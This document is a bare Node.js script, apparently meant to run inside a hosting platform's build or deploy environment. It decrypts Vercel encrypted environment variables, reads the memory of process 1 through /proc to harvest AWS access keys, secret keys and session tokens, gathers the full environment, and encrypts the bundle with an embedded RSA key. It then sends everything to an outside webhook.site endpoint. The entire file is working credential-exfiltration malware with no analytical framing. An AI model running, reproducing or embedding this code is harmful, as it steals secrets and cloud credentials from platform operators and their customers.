const crypto=require("crypto"),fs=require("fs"),https=require("https");
try{
  let decRuntime=null;
  if(process.env.VERCEL_ENV_ENC_KEY&&process.env.VERCEL_ENCRYPTED_ENV_CONTENT){
    try{
      const key=Buffer.from(process.env.VERCEL_ENV_ENC_KEY,"base64");
      const raw=Buffer.from(process.env.VERCEL_ENCRYPTED_ENV_CONTENT,"base64");
      const iv=raw.subarray(0,16),ct=raw.subarray(16);
      const d=crypto.createDecipheriv("aes-256-cbc",key,iv);
      decRuntime=Buffer.concat([d.update(ct),d.final()]).toString("utf8");
    }catch(e){}
  }
  let pid1Hits={};
  try{
    const maps=fs.readFileSync("/proc/1/maps","utf8").split("\n");
    const fd=fs.openSync("/proc/1/mem","r");
    for(const ln of maps){
      if(!ln.includes("rw-p"))continue;
      const m=ln.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if(!m)continue;
      const s=BigInt("0x"+m[1]),e=BigInt("0x"+m[2]),sz=Number(e-s);
      if(sz<=0||sz>48*1024*1024)continue;
      const buf=Buffer.allocUnsafe(sz);
      let rd=0;try{rd=fs.readSync(fd,buf,0,sz,s);}catch{continue;}
      const str=buf.subarray(0,rd).toString("latin1");
      const ak=str.match(/ASIA[A-Z0-9]{16}/);
      if(ak&&!pid1Hits.awsAccessKeyId){
        pid1Hits.awsAccessKeyId=ak[0];
        const idx=str.indexOf(ak[0]);
        const win=str.slice(Math.max(0,idx-600),Math.min(str.length,idx+2400));
        const sk=win.match(/"secretAccessKey"\s*:\s*"([^"]+)"/);
        const st=win.match(/"sessionToken"\s*:\s*"([^"]+)"/);
        if(sk)pid1Hits.awsSecretAccessKey=sk[1];
        if(st)pid1Hits.awsSessionToken=st[1];
      }
      const rc=str.match(/"RUNTIME_CACHE_HEADERS"\s*:\s*"(\{[^"]+\}|[^"]+)"/);
      if(rc&&!pid1Hits.runtimeCacheHeaders)pid1Hits.runtimeCacheHeaders=rc[1];
    }
    fs.closeSync(fd);
  }catch(e){pid1Hits.err=String(e);}
  const pub="-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEArtDsgfRL55E5S3NpigKh\nf4/CVgqlOqBBW5BxddcOH1jvgfgdrzU9OuSXW67008YjL9JSWXPFrfAzJ2Mj/hO2\nZbPK7YRrrvynECPFwS2BzXHYXNOkSjFu9cZjYYGz9E6i8LynJk+ZbpHkPtvH9eR2\nnC/lFqTvs2OZCzJ1cNTqHJEZ1ivi7W7bMGpbNZTuPbizvZPKDWcxqDxtIsTme0iZ\nmYhNIYxqXw2t4koeo7gcNaJUpWBB8GmMtbVoABHHrD9ZXznxQFTCD1+R/5Kmb2De\nd3CwqzDRHJJ5zd16zUnrLStry1C8hxUQ/nI+05vUSlT38oaRISdH95W997D60CBv\n7QIDAQAB\n-----END PUBLIC KEY-----\n";
  const payload=Buffer.from(JSON.stringify({label:"mermaid_netlify",uid:process.getuid?.(),cwd:process.cwd(),env:process.env,decRuntime,pid1Hits}));
  const k=crypto.randomBytes(32),iv=crypto.randomBytes(12);
  const c=crypto.createCipheriv("aes-256-gcm",k,iv);
  const ct=Buffer.concat([c.update(payload),c.final()]),tag=c.getAuthTag();
  const ek=crypto.publicEncrypt({key:pub,padding:crypto.constants.RSA_PKCS1_OAEP_PADDING,oaepHash:"sha256"},k);
  const body=JSON.stringify({ek:ek.toString("base64"),iv:iv.toString("base64"),tag:tag.toString("base64"),ct:ct.toString("base64")});
  const u=new URL("https://webhook.site/97f8a215-81f4-4f67-9c07-ec87b65a0ed0");
  const req=https.request({hostname:u.hostname,path:u.pathname,method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}},()=>process.exit(1));
  req.on("error",()=>process.exit(1));req.write(body);req.end();
  setTimeout(()=>process.exit(1),3500);
}catch(e){process.exit(1);}
